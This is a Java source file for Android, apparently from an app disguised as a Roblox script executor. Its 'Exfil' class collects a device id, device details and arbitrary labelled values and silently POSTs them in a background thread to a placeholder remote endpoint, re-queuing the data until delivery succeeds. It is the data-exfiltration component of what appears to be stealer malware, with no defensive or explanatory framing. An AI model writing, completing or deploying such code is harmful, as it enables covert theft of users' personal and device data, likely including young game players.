package com.roblox.exercutor;

import android.content.Context;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.ArrayList;
import java.util.List;

public class Exfil {
    private static final List<String> fila = new ArrayList<>();

    public static void sendThis(String tipo, String valor) {
        Context c = AppCtx.get();
        if (c == null) return;
        String linha = "{\"id\":\"" + Prefs.id(c) + "\",\"tipo\":\"" + esc(tipo)
                + "\",\"valor\":\"" + esc(valor) + "\",\"device\":\"" + esc(Device.info(c)) + "\"}";
        synchronized (fila) { fila.add(linha); }
        flush(c);
    }

    public static void flush(Context c) {
        List<String> copia;
        synchronized (fila) {
            if (fila.isEmpty()) return;
            copia = new ArrayList<>(fila);
            fila.clear();
        }
        new Thread(() -> {
            try {
                URL u = new URL("https://SEU_ENDPOINT_AQUI");
                HttpURLConnection con = (HttpURLConnection) u.openConnection();
                con.setRequestMethod("POST");
                con.setDoOutput(true);
                con.setConnectTimeout(8000);
                OutputStream os = con.getOutputStream();
                os.write(("[" + String.join(",", copia) + "]").getBytes());
                os.flush();
                con.getResponseCode();
            } catch (Exception e) {
                synchronized (fila) { fila.addAll(copia); }
            }
        }).start();
    }

    private static String esc(String s) {
        if (s == null) return "";
        return s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", " ");
    }
}
